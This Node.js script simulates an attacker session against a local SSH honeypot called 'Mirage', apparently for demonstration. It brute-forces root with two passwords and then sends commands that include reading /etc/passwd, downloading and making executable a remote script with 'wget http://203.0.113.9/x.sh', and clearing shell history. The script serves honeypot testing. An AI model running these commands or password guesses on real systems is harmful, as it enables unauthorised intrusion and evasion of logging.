import ssh2 from 'ssh2';
import { config } from '../src/config.js';

const { Client } = ssh2;

const COMMANDS = [
  'uname -a',
  'whoami',
  'id',
  'cat /etc/passwd',
  'ls -la',
  'ps aux',
  'wget http://203.0.113.9/x.sh',
  'chmod +x x.sh',
  'cat /home/deploy/notes.txt',
  'history -c',
  'exit',
];

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function randomGapMs() {
  return 1000 + Math.floor(Math.random() * 2001);
}

function runDemo() {
  return new Promise((resolve, reject) => {
    const conn = new Client();
    let authAttempt = 0;

    conn.on('ready', () => {
      console.log('Connected and authenticated to Mirage SSH honeypot.');
      conn.shell((err, stream) => {
        if (err) {
          reject(err);
          return;
        }

        let buf = '';
        let promptResolve = null;

        const waitForPrompt = () =>
          new Promise((res) => {
            if (buf.includes('$ ')) {
              buf = '';
              res();
              return;
            }
            promptResolve = res;
          });

        stream.on('data', (chunk) => {
          const text = chunk.toString('utf8');
          process.stdout.write(text);
          buf += text;
          if (promptResolve && buf.includes('$ ')) {
            buf = '';
            const done = promptResolve;
            promptResolve = null;
            done();
          }
        });

        stream.on('close', () => {
          conn.end();
          console.log('\nDemo attacker session finished.');
          resolve();
        });

        (async () => {
          await waitForPrompt();
          for (const cmd of COMMANDS) {
            await sleep(randomGapMs());
            stream.write(`${cmd}\r`);
            if (cmd !== 'exit') {
              await waitForPrompt();
            }
          }
        })().catch(reject);
      });
    });

    conn.on('error', (err) => {
      reject(err);
    });

    conn.connect({
      host: '127.0.0.1',
      port: config.SSH_PORT,
      username: 'root',
      authHandler: (_methodsLeft, _partialSuccess, callback) => {
        authAttempt += 1;
        const password = authAttempt === 1 ? 'root123' : 'admin2026!';
        console.log(`Auth attempt #${authAttempt} with password "${password}"`);
        callback({
          type: 'password',
          username: 'root',
          password,
        });
      },
    });
  });
}

runDemo().catch((err) => {
  console.error('Demo attacker failed:', err.message);
  process.exit(1);
});
